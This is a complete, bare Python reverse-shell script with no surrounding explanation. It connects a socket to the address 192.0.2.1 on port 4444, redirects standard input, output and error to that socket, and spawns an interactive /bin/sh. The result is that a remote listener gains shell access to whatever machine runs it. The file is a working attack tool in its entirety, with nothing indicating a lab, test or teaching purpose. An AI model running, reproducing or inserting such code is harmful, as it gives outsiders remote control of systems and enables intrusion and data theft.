#!/usr/bin/env python3
import socket,subprocess,os,pty
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("192.0.2.1",4444))
[os.dup2(s.fileno(),fd) for fd in (0,1,2)]
pty.spawn("/bin/sh")
